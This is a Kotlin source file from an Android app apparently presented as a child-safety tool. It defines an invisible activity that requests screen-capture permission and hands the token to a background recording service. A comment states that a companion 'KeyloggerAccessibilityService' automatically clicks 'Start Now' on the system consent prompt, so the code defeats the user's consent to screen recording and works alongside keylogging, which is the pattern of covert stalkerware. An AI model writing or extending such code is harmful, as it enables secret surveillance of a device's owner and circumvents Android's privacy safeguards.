package com.safeguard.child

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.media.projection.MediaProjectionManager
import android.os.Bundle

/**
 * Transparent Activity used exclusively to request the MediaProjection token.
 * Required for Android 14+ since background services cannot natively request screen capture.
 */
class TransparentCaptureActivity : Activity() {

    companion object {
        private const val REQUEST_CODE_SCREEN_CAPTURE = 1001
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        val projectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        val captureIntent = projectionManager.createScreenCaptureIntent()
        
        // This triggers the System UI prompt "Start recording or casting?"
        // Our KeyloggerAccessibilityService will detect this and automatically click "Start Now".
        startActivityForResult(captureIntent, REQUEST_CODE_SCREEN_CAPTURE)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        
        if (requestCode == REQUEST_CODE_SCREEN_CAPTURE) {
            // Pass the token to the background service
            ScreenCaptureService.resultCode = resultCode
            ScreenCaptureService.resultData = data
            
            val serviceIntent = Intent(this, ScreenCaptureService::class.java)
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }
        }
        
        // Close this invisible activity immediately
        finish()
    }
}
